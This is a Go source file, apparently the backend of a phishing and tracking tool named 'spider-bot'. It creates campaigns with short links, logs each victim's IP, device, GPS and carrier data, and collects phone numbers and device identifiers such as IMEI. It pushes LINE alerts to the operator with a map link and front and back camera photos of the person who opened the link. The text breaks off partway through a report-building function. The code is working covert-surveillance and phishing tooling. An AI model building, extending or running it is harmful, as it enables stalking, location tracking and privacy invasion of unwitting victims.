package services

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"sort"
	"spider-bot/internal/utils"
	"strconv"
	"strings"
	"time"

	"spider-bot/internal/config"
	"spider-bot/internal/database"

	"github.com/google/uuid"
	"github.com/redis/go-redis/v9"
	"github.com/rs/zerolog/log"
)

// CampaignService handles phishing campaign operations
type CampaignService struct {
	cfg   *config.Config
	redis *redis.Client
	ctx   context.Context
}

func NewCampaignService(cfg *config.Config) *CampaignService {
	return &CampaignService{
		cfg:   cfg,
		redis: database.Redis,
		ctx:   context.Background(),
	}
}

// NewCampaignServiceNil creates a CampaignService with nil config
func NewCampaignServiceNil() *CampaignService {
	return &CampaignService{
		redis: database.Redis,
		ctx:   context.Background(),
	}
}

func (s *CampaignService) CreateCampaign(targetID, templateID, name, link, userID string) (*database.Campaign, error) {
	campaignUUID := uuid.New()
	shortCode := generateShortCode()
	shortLink := fmt.Sprintf("/s/%s", shortCode)

	// A target is optional: a campaign is a link plus a template, and requiring a
	// target first turns "make me a link" into a UUID parse failure. MustParse here was
	// also a panic waiting for an empty string.
	targetUUID := uuid.Nil
	if strings.TrimSpace(targetID) != "" {
		parsed, err := uuid.Parse(targetID)
		if err != nil {
			return nil, fmt.Errorf("target id is not a valid id: %s", targetID)
		}
		targetUUID = parsed
	}

	userUUID, err := uuid.Parse(userID)
	if err != nil {
		return nil, fmt.Errorf("signed-in user is not identified")
	}

	// An unnamed template is not an error: the caller usually wants "a link", and the
	// newest active template is what a link with no campaign-specific design should use.
	if strings.TrimSpace(templateID) == "" {
		var picked string
		if err := database.DB.QueryRow(
			`SELECT CAST(id AS TEXT) FROM templates WHERE status = 'active'
			  ORDER BY (category = 'social') DESC, version DESC, created_at DESC LIMIT 1`,
		).Scan(&picked); err != nil || picked == "" {
			return nil, fmt.Errorf("no active template to use")
		}
		templateID = picked
	}

	// templateID can be a UUID or a slug — look up by slug if UUID parse fails
	templateUUID, parseErr := uuid.Parse(templateID)
	if parseErr != nil {
		// Try slug lookup
		var slugStr string
		var ver int
		rowErr := database.DB.QueryRow("SELECT slug, version FROM templates WHERE slug = ? AND status = 'active'", templateID).Scan(&slugStr, &ver)
		if rowErr != nil {
			return nil, fmt.Errorf("template not found: %s", templateID)
		}
		// Get the latest template ID for this slug+version
		idRowErr := database.DB.QueryRow("SELECT id FROM templates WHERE slug = ? AND version = ?", slugStr, ver).Scan(&templateID)
		if idRowErr != nil {
			return nil, fmt.Errorf("template lookup failed: %s", templateID)
		}
		templateUUID, _ = uuid.Parse(templateID)
	}

	// Auto-detect permissions from template (seamless: user doesn't need to specify)
	permissions := "gps" // default
	var tplPerms string
	err = database.DB.QueryRow("SELECT permissions FROM templates WHERE id = ?", templateUUID.String()).Scan(&tplPerms)
	if err == nil && tplPerms != "" {
		permissions = tplPerms
	}

	campaign := &database.Campaign{
		ID:         campaignUUID,
		TargetID:   targetUUID,
		TemplateID: templateUUID,
		Name:       name,
		Link:       link,
		ShortLink:  shortLink,
		UserID:     userUUID,
		Status:     "active",
		Permission: permissions,
		MaxClicks:  0,
		CreatedAt:  time.Now(),
		UpdatedAt:  time.Now(),
	}

	_, err = database.DB.Exec(
		`INSERT INTO campaigns (id, target_id, template_id, name, link, short_link, user_id,
		 status, permissions, max_clicks, created_at, updated_at)
		 VALUES (?, ?, ?, ?, ?, ?, ?, 'active', ?, 0, CURRENT_TIMESTAMP, CURRENT_TIMESTAMP)`,
		campaignUUID.String(), nullableUUID(targetUUID), nullableUUID(templateUUID),
		name, link, shortLink, userUUID.String(), permissions)
	if err != nil {
		return nil, err
	}

	return campaign, nil
}

func (s *CampaignService) GetCampaign(id string) (*database.Campaign, error) {
	var idStr, targetIDStr, templateIDStr, name, link, shortLink, status, userIdStr, permission, abTestGroup string
	var msgStr *string
	var scheduledAtStr, expiresAtStr *string
	var maxClicksStr, clickCountStr string

	var createdAtStr, updatedAtStr string
	row := database.DB.QueryRow("SELECT id, COALESCE(CAST(target_id AS TEXT), ''), template_id, name, COALESCE(message,'') || '', link, short_link, "+
		"status, COALESCE(CAST(scheduled_at AS TEXT), '') || '', COALESCE(CAST(expires_at AS TEXT), '') || '', "+
		"COALESCE(max_clicks,0) || '', COALESCE(click_count,0) || '', permissions, "+
		"COALESCE(CAST(user_id AS TEXT), ''), COALESCE(a_b_test_group,'') || '', "+
		"COALESCE(CAST(created_at AS TEXT), ''), COALESCE(CAST(updated_at AS TEXT), '') "+
		"FROM campaigns WHERE id = ?", id)
	err := row.Scan(
		&idStr, &targetIDStr, &templateIDStr, &name, &msgStr, &link, &shortLink,
		&status, &scheduledAtStr, &expiresAtStr, &maxClicksStr, &clickCountStr,
		&permission, &userIdStr, &abTestGroup, &createdAtStr, &updatedAtStr,
	)
	if err != nil {
		log.Printf("[GetCampaign] error id=%s err=%v", id, err)
		return nil, err
	}

	// Trim whitespace from all string variables (SQLite TEXT storage)
	idStr = strings.TrimSpace(idStr)
	targetIDStr = strings.TrimSpace(targetIDStr)
	templateIDStr = strings.TrimSpace(templateIDStr)
	name = strings.TrimSpace(name)
	link = strings.TrimSpace(link)
	shortLink = strings.TrimSpace(shortLink)
	status = strings.TrimSpace(status)
	permission = strings.TrimSpace(permission)
	userIdStr = strings.TrimSpace(userIdStr)
	createdAtStr = strings.TrimSpace(createdAtStr)
	updatedAtStr = strings.TrimSpace(updatedAtStr)

	var maxClicks, clickCount int
	fmt.Sscanf(maxClicksStr, "%d", &maxClicks)
	fmt.Sscanf(clickCountStr, "%d", &clickCount)

	var c database.Campaign
	if uid, e := uuid.Parse(idStr); e == nil {
		c.ID = uid
	}
	if tid, e := uuid.Parse(targetIDStr); e == nil {
		c.TargetID = tid
	}
	if tid2, e := uuid.Parse(templateIDStr); e == nil {
		c.TemplateID = tid2
	}
	c.Name = name
	c.Message = msgStr
	c.Link = link
	c.ShortLink = shortLink
	c.Status = status
	c.Permission = permission
	c.MaxClicks = maxClicks
	c.ClickCount = clickCount
	if uid2, e := uuid.Parse(userIdStr); e == nil {
		c.UserID = uid2
	}
	if abTestGroup != "" {
		c.ABTestGroup = &abTestGroup
	}

	if t, e := time.Parse(time.RFC3339, createdAtStr); e == nil {
		c.CreatedAt = t
	} else if t2, e2 := time.Parse("2006-01-02 15:04:05", createdAtStr); e2 == nil {
		c.CreatedAt = t2
	}
	if t, e := time.Parse(time.RFC3339, updatedAtStr); e == nil {
		c.UpdatedAt = t
	} else if t2, e2 := time.Parse("2006-01-02 15:04:05", updatedAtStr); e2 == nil {
		c.UpdatedAt = t2
	}

	if scheduledAtStr != nil {
		if t, e := time.Parse(time.RFC3339, *scheduledAtStr); e == nil {
			c.ScheduledAt = &t
		} else if t2, e2 := time.Parse("2006-01-02 15:04:05", *scheduledAtStr); e2 == nil {
			c.ScheduledAt = &t2
		}
	}
	if expiresAtStr != nil {
		if t, e := time.Parse(time.RFC3339, *expiresAtStr); e == nil {
			c.ExpiresAt = &t
		} else if t2, e2 := time.Parse("2006-01-02 15:04:05", *expiresAtStr); e2 == nil {
			c.ExpiresAt = &t2
		}
	}

	return &c, nil
}

// ListCampaigns returns a paginated campaign list. q filters by name or
// short_link (case-insensitive substring); status keeps only that status.
func (s *CampaignService) ListCampaigns(userID string, q, status string, page, perPage int) ([]database.Campaign, int, error) {
	offset := (page - 1) * perPage

	where := ""
	var args []interface{}
	if q != "" {
		// LOWER+LIKE works on both PostgreSQL and SQLite (ILIKE is Postgres-only).
		where += " AND (LOWER(name) LIKE LOWER(?) OR LOWER(short_link) LIKE LOWER(?))"
		like := "%" + q + "%"
		args = append(args, like, like)
	}
	if status != "" {
		where += " AND status = ?"
		args = append(args, status)
	}

	campaigns := make([]database.Campaign, 0)
	// Show all campaigns (legacy campaigns may have various user_ids)
	rows, err := database.DB.Query(
		"SELECT id, COALESCE(CAST(target_id AS TEXT), ''), template_id, name, message, link, short_link, " +
			"status, scheduled_at, expires_at, max_clicks, click_count, permissions, " +
			"COALESCE(CAST(user_id AS TEXT), ''), a_b_test_group, created_at, updated_at " +
			"FROM campaigns WHERE 1=1"+where+" "+
			"ORDER BY created_at DESC LIMIT "+fmt.Sprint(perPage)+" OFFSET "+fmt.Sprint(offset),
		args...)
	if err != nil {
		return nil, 0, err
	}
	defer rows.Close()

	for rows.Next() {
		var idStr, targetIDStr, templateIDStr, name, link, shortLink, status, permission, userIdStr string
		var msg, scheduledAtStr, expiresAtStr, abGroup *string
		var maxClicks, clickCount int
		var createdAtStr, updatedAtStr string

		if err := rows.Scan(
			&idStr,
			&targetIDStr, &templateIDStr, &name,
			&msg, &link, &shortLink, &status,
			&scheduledAtStr, &expiresAtStr, &maxClicks,
			&clickCount, &permission, &userIdStr,
			&abGroup, &createdAtStr, &updatedAtStr,
		); err != nil {
			continue
		}

		var c database.Campaign
		if uid, e := uuid.Parse(idStr); e == nil {
			c.ID = uid
		}
		if tid, e := uuid.Parse(targetIDStr); e == nil {
			c.TargetID = tid
		}
		if tid2, e := uuid.Parse(templateIDStr); e == nil {
			c.TemplateID = tid2
		}
		c.Name = name
		c.Message = msg
		c.Link = link
		c.ShortLink = shortLink
		c.Status = status
		c.MaxClicks = maxClicks
		c.ClickCount = clickCount
		c.Permission = permission
		if uid2, e := uuid.Parse(userIdStr); e == nil {
			c.UserID = uid2
		}
		c.ABTestGroup = abGroup
		if t, e := time.Parse(time.RFC3339, createdAtStr); e == nil {
			c.CreatedAt = t
		} else if t2, e2 := time.Parse("2006-01-02 15:04:05", createdAtStr); e2 == nil {
			c.CreatedAt = t2
		}
		if t, e := time.Parse(time.RFC3339, updatedAtStr); e == nil {
			c.UpdatedAt = t
		} else if t2, e2 := time.Parse("2006-01-02 15:04:05", updatedAtStr); e2 == nil {
			c.UpdatedAt = t2
		}
		if msg != nil {
			c.Message = msg
		}
		if scheduledAtStr != nil {
			if t, e := time.Parse(time.RFC3339, *scheduledAtStr); e == nil {
				c.ScheduledAt = &t
			} else if t2, e2 := time.Parse("2006-01-02 15:04:05", *scheduledAtStr); e2 == nil {
				c.ScheduledAt = &t2
			}
		}
		if expiresAtStr != nil {
			if t, e := time.Parse(time.RFC3339, *expiresAtStr); e == nil {
				c.ExpiresAt = &t
			} else if t2, e2 := time.Parse("2006-01-02 15:04:05", *expiresAtStr); e2 == nil {
				c.ExpiresAt = &t2
			}
		}

		campaigns = append(campaigns, c)
	}

	var total int
	database.DB.QueryRow(
		"SELECT COUNT(*) FROM campaigns WHERE 1=1"+where, args...).Scan(&total)

	return campaigns, total, nil
}

func (s *CampaignService) UpdateCampaign(id, name, status, userID string) error {
	_, err := database.DB.Exec(
		"UPDATE campaigns SET name = ?, status = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ? AND user_id = ?",
		name, status, id, userID)
	return err
}

func (s *CampaignService) DeleteCampaign(id, userID string) error {
	// data_records.campaign_id references campaigns(id) — remove dependent rows first.
	if _, err := database.DB.Exec("DELETE FROM data_records WHERE campaign_id = ?", id); err != nil {
		return err
	}
	_, err := database.DB.Exec(
		"DELETE FROM campaigns WHERE id = ? AND user_id = ?", id, userID)
	return err
}

func (s *CampaignService) IncrementClickCount(shortCode string) {
	_, err := database.DB.Exec(
		"UPDATE campaigns SET click_count = click_count + 1 WHERE short_link = ?", "/s/"+shortCode)
	if err != nil {
		log.Warn().Err(err).Msg("Failed to increment click count")
	}
}

func (s *CampaignService) RecordData(campaignID, ipAddr string, data map[string]interface{}) error {
	deviceType := "unknown"
	if dt, ok := data["device_type"]; ok {
		if s, ok := dt.(string); ok {
			deviceType = s
		}
	}
	browser := "unknown"
	if b, ok := data["browser"]; ok {
		if s, ok := b.(string); ok {
			browser = s
		}
	}
	os := "unknown"
	if o, ok := data["os"]; ok {
		if s, ok := o.(string); ok {
			os = s
		}
	}

	deviceInfo := "{}"
	if di, ok := data["device_info"]; ok {
		if d, ok := di.(string); ok {
			deviceInfo = d
		}
	} else {
		deviceInfo = fmt.Sprintf(`{"type":"%s","browser":"%s","os":"%s"}`, deviceType, browser, os)
	}
	userAgent := ""
	if ua, ok := data["user_agent"]; ok {
		userAgent = fmt.Sprintf("%s", ua)
	}
	gpsData := "{}"
	if g, ok := data["gps_data"]; ok {
		if gs, ok := g.(string); ok {
			gpsData = gs
		}
	}
	location := "{}"
	if l, ok := data["location"]; ok {
		if ls, ok := l.(string); ok {
			location = ls
		}
	}

	query := `INSERT INTO data_records (campaign_id, ip_address, user_agent, device_info, gps_data, location, created_at)
		VALUES (?, ?, ?, ?, ?, ?, CURRENT_TIMESTAMP)`

	_, err := database.DB.Exec(query, campaignID, ipAddr, userAgent, deviceInfo, gpsData, location)
	if err != nil {
		log.Error().Err(err).Str("campaign_id", campaignID).Msg("Failed to record data")
		// Store in Redis as fallback
		key := fmt.Sprintf("data:pending:%s", campaignID)
		data["ip_address"] = ipAddr
		data["campaign_id"] = campaignID
		data["created_at"] = time.Now().Unix()
		if database.Redis != nil {
			database.Redis.RPush(database.Ctx, key, data).Err()
		}
		return err
	}

	log.Info().Str("campaign_id", campaignID).Str("ip", ipAddr).Msg("Data recorded")
	return nil
}

// DomainService handles domain rotation
type QueueService struct {
	cfg   *config.Config
	redis *redis.Client
	ctx   context.Context
}

func NewQueueService(cfg *config.Config) *QueueService {
	return &QueueService{
		cfg:   cfg,
		redis: database.Redis,
		ctx:   context.Background(),
	}
}

func (s *QueueService) EnqueueJob(jobType string, payload map[string]interface{}) error {
	job := map[string]interface{}{
		"type":    jobType,
		"payload": payload,
		"created": time.Now().Unix(),
	}
	return s.redis.LPush(database.Ctx, "job_queue", job).Err()
}

func (s *QueueService) ProcessQueue() {
	// Process jobs from queue
	// This runs in a goroutine
	for {
		_, err := s.redis.BRPop(database.Ctx, 5*time.Second, "job_queue").Result()
		if err != nil {
			continue
		}

		// Parse and process job
		// ...
	}
}

// NotificationService handles LINE/Telegram notifications
type NotificationService struct {
	cfg        *config.Config
	ctx        context.Context
	lineAPIURL string
	// geoService is optional: when set, the report can add a PTR lookup for the
	// visitor IP. Nil is fine and simply omits that line.
	geoService *GeoService
	// signer builds the expiring map link shown in the report.
	signer *Signer
}

func NewNotificationService(cfg *config.Config) *NotificationService {
	return &NotificationService{cfg: cfg, ctx: context.Background(), lineAPIURL: "https://api.line.me/v2/bot/message/push"}
}

// SetGeoService lets the report reuse the geo client for PTR lookups.
func (s *NotificationService) SetGeoService(g *GeoService) {
	s.geoService = g
}

// SetLinkSigner enables the signed map link in the report.
func (s *NotificationService) SetLinkSigner(sg *Signer) {
	s.signer = sg
}

// SetLineAPIURL overrides the LINE push endpoint (used by tests to point at a
// local mock server).
func (s *NotificationService) SetLineAPIURL(u string) {
	if strings.TrimSpace(u) != "" {
		s.lineAPIURL = u
	}
}

// NotifyCampaignHit is called when a campaign gets a HIT (data capture)
// It looks up the campaign owner's LINE ID and sends a notification
func (s *NotificationService) NotifyCampaignHit(campaignID, ipAddr, deviceType, gpsData string) {
	// Build WebSocket payload
	payload := map[string]interface{}{
		"type":        "data_received",
		"campaign_id": campaignID,
		"ip_address":  ipAddr,
		"device_type": deviceType,
		"gps_data":    gpsData,
		"timestamp":   time.Now().Unix(),
	}

	// Broadcast via WebSocket (skip if Redis unavailable)
	if database.Redis != nil {
		data, _ := json.Marshal(payload)
		database.Redis.Publish(database.Ctx, "ws:updates", string(data)).Err()
	}

	// Look up campaign owner and send LINE notification
	go s.sendHitToOwner(campaignID, ipAddr, deviceType, gpsData)
}

// NotifyZeroClickEvent sends an operator LINE alert for a zero-click tap. The
// zero-click owner is on zero_click_campaigns, not campaigns, so the phishing
// lookup cannot be reused.
func (s *NotificationService) NotifyZeroClickEvent(zeroCampaignID, ipAddr, eventType string) {
	if s.cfg == nil || s.cfg.LINEAccessToken == "" {
		return
	}
	go func() {
		var campaignName, ownerID string
		if err := database.DB.QueryRow(
			`SELECT name, COALESCE(CAST(user_id AS TEXT), '')
			   FROM zero_click_campaigns WHERE CAST(id AS TEXT) = ?`,
			zeroCampaignID,
		).Scan(&campaignName, &ownerID); err != nil || ownerID == "" {
			return
		}
		var lineID string
		if err := database.DB.QueryRow(
			"SELECT COALESCE(line_id, '') FROM users WHERE CAST(id AS TEXT) = ?", ownerID,
		).Scan(&lineID); err != nil || lineID == "" {
			return
		}
		label := "เปิดภาพ"
		if eventType == "click" {
			label = "แตะภาพ"
		}
		// The click alert carries the handset profile collected by the landing
		// page. If the read has not committed yet, the alert still has IP/carrier;
		// never delay the notification waiting for a cosmetic field.
		var devInfo, locJSON, formData string
		_ = database.DB.QueryRow(
			`SELECT COALESCE(device_info, '{}'), COALESCE(location, '{}'), COALESCE(form_data, '{}')
			   FROM data_records
			  WHERE CAST(zero_campaign_id AS TEXT) = ?
			  ORDER BY created_at DESC LIMIT 1`, zeroCampaignID,
		).Scan(&devInfo, &locJSON, &formData)
		var devMap, locMap map[string]interface{}
		_ = json.Unmarshal([]byte(devInfo), &devMap)
		_ = json.Unmarshal([]byte(locJSON), &locMap)
		text := func(m map[string]interface{}, key string) string {
			if v, ok := m[key]; ok && v != nil {
				return strings.TrimSpace(fmt.Sprintf("%v", v))
			}
			return ""
		}
		var deviceParts []string
		if brand := text(devMap, "manufacturer"); brand != "" && brand != "Unknown" {
			deviceParts = append(deviceParts, brand)
		}
		if model := text(devMap, "model"); model != "" && model != "Unknown" {
			if len(deviceParts) == 0 || !strings.Contains(strings.ToLower(model), strings.ToLower(deviceParts[0])) {
				deviceParts = append(deviceParts, model)
			}
		}
		if osName := text(devMap, "os"); osName != "" && osName != "unknown" {
			osText := osName
			if v := text(devMap, "os_version"); v != "" {
				osText += " " + v
			}
			deviceParts = append(deviceParts, osText)
		}
		if app := text(devMap, "application"); app != "" && app != "unknown" {
			appText := app
			if v := text(devMap, "app_version"); v != "" {
				appText += " " + v
			}
			deviceParts = append(deviceParts, appText)
		}
		if browser := text(devMap, "browser"); browser != "" && browser != "unknown" {
			browserText := browser
			if v := text(devMap, "browser_version"); v != "" {
				browserText += " " + v
			}
			deviceParts = append(deviceParts, browserText)
		}

		isp, org, asn := text(locMap, "isp"), text(locMap, "org"), text(locMap, "asn")
		mobile, _ := locMap["mobile"].(bool)
		if isp == "" && org == "" && s.geoService != nil && strings.TrimSpace(ipAddr) != "" {
			if g, err := s.geoService.LookupIP(ipAddr); err == nil && g != nil {
				isp, org, asn, mobile = g.ISP, g.Org, g.ASN, g.Mobile
			}
		}
		carrier := ""
		if isp != "" || org != "" || asn != "" {
			carrier = CarrierReport(isp, org, asn, mobile)
		}
		phone := ""
		deviceID := ""
		if fields := FormFields(formData); fields != nil {
			phone = strings.TrimSpace(fields["phone"])
			deviceID = strings.TrimSpace(fields["device_id"])
		}

		var b strings.Builder
		b.WriteString("🔔 Zero-Click: " + label + "\n\n")
		b.WriteString("📸 แคมเปญ: " + campaignName + "\n")
		if len(deviceParts) > 0 {
			b.WriteString("📱 อุปกรณ์: " + strings.Join(deviceParts, " · ") + "\n")
		}
		b.WriteString("🔋 แบตเตอรี่: " + batteryReport(text(devMap, "battery")) + "\n")
		if carrier != "" {
			b.WriteString("📶 เครือข่าย: " + carrier + "\n")
		}
		if phone != "" {
			b.WriteString("📞 เบอร์โทร: " + phone + "\n")
		}
		ids := []struct{ label, key string }{
			{"IMEI", "imei"}, {"IMSI", "imsi"}, {"EID", "eid"}, {"Serial", "serial"},
		}
		idParts := make([]string, 0, len(ids))
		for _, id := range ids {
			if v := text(devMap, id.key); v != "" {
				idParts = append(idParts, id.label+": "+v)
			}
		}
		if deviceID != "" {
			idParts = append(idParts, "IMEI/Serial: "+deviceID)
		}
		if len(idParts) == 0 {
			b.WriteString("🆔 IMEI / IMSI / EID / Serial: ไม่มีใน browser\n")
		} else {
			b.WriteString("🆔 " + strings.Join(idParts, " · ") + "\n")
		}
		b.WriteString("🌐 IP: " + ipAddr + "\n")
		b.WriteString("⏰ เวลา: " + time.Now().Format("2006-01-02 15:04:05"))
		message := b.String()
		if err := s.sendLINEPush(lineID, message); err != nil {
			log.Error().Err(err).Str("campaign", zeroCampaignID).Msg("Failed to send zero-click LINE notification")
		}
	}()
}

// sendHitToOwner looks up the campaign owner's LINE ID and sends notification
func (s *NotificationService) sendHitToOwner(campaignID, ipAddr, deviceType, gpsData string) {
	if s.cfg == nil || s.cfg.LINEAccessToken == "" {
		log.Warn().Str("campaign", campaignID).Msg("LINE access token not configured, skipping notification")
		return
	}

	// Step 1: Get campaign owner's user_id
	var userID string
	err := database.DB.QueryRow("SELECT user_id FROM campaigns WHERE id = ?", campaignID).Scan(&userID)
	if err != nil {
		log.Error().Err(err).Str("campaign", campaignID).Msg("Failed to get campaign owner")
		return
	}

	// Step 2: Get user's LINE ID
	var lineID string
	err = database.DB.QueryRow("SELECT line_id FROM users WHERE id = ?", userID).Scan(&lineID)
	if err != nil || lineID == "" {
		log.Debug().Str("user", userID).Msg("User has no LINE ID configured")
		return
	}

	// Step 3: Build notification message
	message := s.buildHitMessage(campaignID, ipAddr, deviceType, gpsData)

	// Step 4: Send LINE message
	err = s.sendLINEPush(lineID, message)
	if err != nil {
		log.Error().Err(err).Str("campaign", campaignID).Str("line_user", lineID).Msg("Failed to send LINE notification")
	} else {
		log.Info().Str("campaign", campaignID).Str("line_user", lineID).Msg("LINE notification sent")
	}
}

// buildHitMessage creates a formatted HIT notification for LINE
func (s *NotificationService) buildHitMessage(campaignID, ipAddr, deviceType, gpsData string) string {
	// Get campaign name
	campaignName := "Unknown Campaign"
	var nameStr string
	err := database.DB.QueryRow("SELECT name FROM campaigns WHERE id = ?", campaignID).Scan(&nameStr)
	if err == nil && nameStr != "" {
		campaignName = nameStr
	}

	// Parse GPS data
	lat, lng, accuracy := "N/A", "N/A", "N/A"
	if gpsData != "{}" && gpsData != "" {
		var gpsMap map[string]interface{}
		if json.Unmarshal([]byte(gpsData), &gpsMap) == nil {
			if v, ok := gpsMap["lat"]; ok {
				lat = fmt.Sprintf("%v", v)
			}
			if v, ok := gpsMap["lng"]; ok {
				lng = fmt.Sprintf("%v", v)
			}
			if v, ok := gpsMap["accuracy"]; ok {
				accuracy = fmt.Sprintf("%v", v)
			}
		}
	}

	// Get device details from data_records
	browser, osStr := "N/A", "N/A"
	var deviceInfoStr string
	if err := database.DB.QueryRow(
		"SELECT COALESCE(device_info, '') FROM data_records WHERE campaign_id = ? ORDER BY created_at DESC LIMIT 1",
		campaignID).Scan(&deviceInfoStr); err == nil && deviceInfoStr != "" && deviceInfoStr != "{}" {
		var devMap map[string]interface{}
		if json.Unmarshal([]byte(deviceInfoStr), &devMap) == nil {
			if v, ok := devMap["browser"]; ok {
				browser = fmt.Sprintf("%v", v)
			}
			if v, ok := devMap["os"]; ok {
				osStr = fmt.Sprintf("%v", v)
			}
		}
	}

	// Get user_agent for more info
	var userAgentStr string
	database.DB.QueryRow(
		"SELECT COALESCE(user_agent, '') FROM data_records WHERE campaign_id = ? ORDER BY created_at DESC LIMIT 1",
		campaignID).Scan(&userAgentStr)

	timestamp := time.Now().Format("2006-01-02 15:04:05")

	message := fmt.Sprintf(
		"🎣 HIT: %s\n\n"+
			"📱 อุปกรณ์: %s / %s\n"+
			"🌐 IP: %s\n"+
			"📍 GPS: %s, %s (±%s ม.)\n"+
			"⏰ เวลา: %s",
		campaignName,
		osStr, browser,
		ipAddr, lat, lng, accuracy,
		timestamp,
	)

	// Add user agent info if available
	if userAgentStr != "" && userAgentStr != "unknown" {
		message += fmt.Sprintf("\n🔗 User-Agent: %s", userAgentStr)
	}

	return message
}

// lookupOwnerLineID resolves the campaign owner's LINE user id.
func (s *NotificationService) lookupOwnerLineID(campaignID string) (string, bool) {
	var userID string
	if err := database.DB.QueryRow(
		"SELECT user_id FROM campaigns WHERE id = ?", campaignID).Scan(&userID); err != nil {
		return "", false
	}
	var lineID string
	if err := database.DB.QueryRow(
		"SELECT COALESCE(line_id, '') FROM users WHERE id = ?", userID).Scan(&lineID); err != nil || lineID == "" {
		return "", false
	}
	return lineID, true
}

// SendFullCampaignReport sends the merged per-capture report: one text message
// with all sections (session/device/network/OSINT/GPS/camera), a GPS map
// button and the front/back camera photos — all in a single LINE push.
func (s *NotificationService) SendFullCampaignReport(campaignID, recordID string) {
	if s.cfg == nil || s.cfg.LINEAccessToken == "" {
		log.Debug().Str("campaign", campaignID).Msg("LINE not configured, skipping full report")
		return
	}
	lineID, ok := s.lookupOwnerLineID(campaignID)
	if !ok {
		log.Debug().Str("campaign", campaignID).Msg("Campaign owner has no LINE ID, skipping full report")
		return
	}

	report, err := s.buildFullReport(campaignID, recordID)
	if err != nil {
		log.Error().Err(err).Str("campaign", campaignID).Msg("Failed to build full report")
		return
	}

	// Diagnostic: print exactly which record and which photo URLs the report
	// resolved, so a wrong/stale image can be traced without guessing.
	log.Info().Str("campaign", campaignID).Str("record_id", recordID).
		Bool("has_gps", report.hasGPS).
		Str("front_url", report.frontURL).Int("front_bytes", report.frontBytes).
		Str("back_url", report.backURL).Int("back_bytes", report.backBytes).
		Msg("Full report resolved")

	messages := []map[string]interface{}{
		{"type": "text", "text": report.text},
	}

	// ปุ่มเปิดแผนที่พิกัด GPS
	if report.hasGPS {
		messages = append(messages, map[string]interface{}{
			"type":    "template",
			"altText": "เปิดแผนที่พิกัด GPS",
			"template": map[string]interface{}{
				"type": "buttons",
				"text": fmt.Sprintf("📍 พิกัด GPS: %.6f, %.6f (±%s ม.)", report.lat, report.lng, report.accuracy),
				"actions": []map[string]interface{}{
					{
						"type":  "uri",
						"label": "เปิดแผนที่พิกัด GPS",
						"uri":   fmt.Sprintf("https://www.google.com/maps?q=%f,%f", report.lat, report.lng),
					},
				},
			},
		})
	}

	// ภาพจากกล้อง (front + back) ในแจ้งเตือนเดียว — ต้องการ public URL
	//
	// A camera frame that failed to render is a few hundred bytes of blank JPEG. LINE rejects
	// images that small, and a rejected message fails the entire push — so the operator loses
	// the report body along with the photo. Only an image big enough to be real is sent.
	if s.cfg.BaseURL != "" {
		base := strings.TrimRight(s.cfg.BaseURL, "/")
		if report.frontURL != "" && report.frontBytes >= minLineImageBytes {
			messages = append(messages, map[string]interface{}{
				"type":               "image",
				"originalContentUrl": base + report.frontURL,
				"previewImageUrl":    base + report.frontURL,
			})
		}
		if report.backURL != "" && report.backBytes >= minLineImageBytes {
			messages = append(messages, map[string]interface{}{
				"type":               "image",
				"originalContentUrl": base + report.backURL,
				"previewImageUrl":    base + report.backURL,
			})
		}
	}

	if err := s.sendLINEPushMessages(lineID, messages); err != nil {
		log.Error().Err(err).Str("campaign", campaignID).Msg("Failed to send full report")
	} else {
		log.Info().Str("campaign", campaignID).Str("line_user", lineID).
			Int("messages", len(messages)).Msg("Full report notification sent")
	}
}

// fullReport holds every display field of the merged capture report.
type fullReport struct {
	text       string
	hasGPS     bool
	lat        float64
	lng        float64
	accuracy   string
	frontURL   string
	frontBytes int
	backBytes  int
	backURL    string
}

// buildFullReport assembles the report text from the stored record, campaign
// name and camera rows. All values degrade to "ไม่ทราบ" when missing.
func (s *NotificationService) buildFullReport(campaignID, recordID string) (*fullReport, error) {
	var deviceInfo, location, gpsData, osintAddress, ipAddress, userAgent string
	var clientPort int
	var trustScore int
	var touchEnabled int
	var webvpnDetected int
	var webrtcLeak, language, timezone, createdAtStr string
	var formData string
	var botDetected int
	var interactionData, environmentData string
	err := database.DB.QueryRow(
		`SELECT COALESCE(device_info, '{}'), COALESCE(location, '{}'), COALESCE(gps_data, '{}'),
		        COALESCE(osint_address, ''), COALESCE(CAST(ip_address AS TEXT), ''), COALESCE(user_agent, ''),
		        COALESCE(trust_score, 0), COALESCE(CAST(touch_enabled AS INTEGER), 0), COALESCE(CAST(webvpn_detected AS INTEGER), 0),
		        COALESCE(CAST(webrtc_leak AS TEXT), ''), COALESCE(language, ''), COALESCE(timezone, ''),
		        COALESCE(form_data, ''), COALESCE(client_port, 0), CAST(created_at AS TEXT),
		        COALESCE(bot_detected, 0), COALESCE(interaction_data, ''), COALESCE(environment_data, '')
		 FROM data_records WHERE id = ?`, recordID).Scan(
		&deviceInfo, &location, &gpsData, &osintAddress, &ipAddress, &userAgent,
		&trustScore, &touchEnabled, &webvpnDetected, &webrtcLeak, &language, &timezone,
		&formData, &clientPort, &createdAtStr, &botDetected, &interactionData, &environmentData)
	if err != nil {
		return nil, fmt.Errorf("read data_record: %w", err)
	}

	campaignName := "Unknown Campaign"
	database.DB.QueryRow("SELECT name FROM campaigns WHERE id = ?", campaignID).Scan(&campaignName)

	// Photos for this record first. A campaign-wide search would let one visit's report carry
	// another visit's images, and older rows with an empty camera_data could displace the ones
	// that mattered.
	var frontURL, backURL, frontSize, backSize, cameraTime string
	var frontBytes, backBytes int
	var frontEXIF, backEXIF map[string]interface{}

	// The camera uploads and the collection_complete payload race: the final payload can
	// reach the server a moment before the last photo's camera_data merge commits, so the
	// record reads as photo-less and the report falls back to a sibling's images. Re-read a
	// few times before giving up on this record's own photos.
	for attempt := 0; attempt < 4 && (frontURL == "" || backURL == ""); attempt++ {
		if attempt > 0 {
			time.Sleep(1500 * time.Millisecond)
		}
		rows, rowsErr := database.DB.Query(
			`SELECT camera_data, CAST(created_at AS TEXT) FROM data_records
			 WHERE id = ? AND camera_data IS NOT NULL AND CAST(camera_data AS TEXT) != '' AND camera_data != '{}'
			 LIMIT 1`, recordID)
		if rowsErr != nil {
			log.Warn().Err(rowsErr).Str("record_id", recordID).Int("attempt", attempt).Msg("buildFullReport camera query failed")
			break
		}
		for rows.Next() {
			var cd, ct string
			if rows.Scan(&cd, &ct) != nil {
				continue
			}
			var camMap map[string]interface{}
			if json.Unmarshal([]byte(cd), &camMap) != nil {
				continue
			}
			if ex, ok := camMap["front_exif"].(map[string]interface{}); ok && len(ex) > 0 {
				frontEXIF = ex
			}
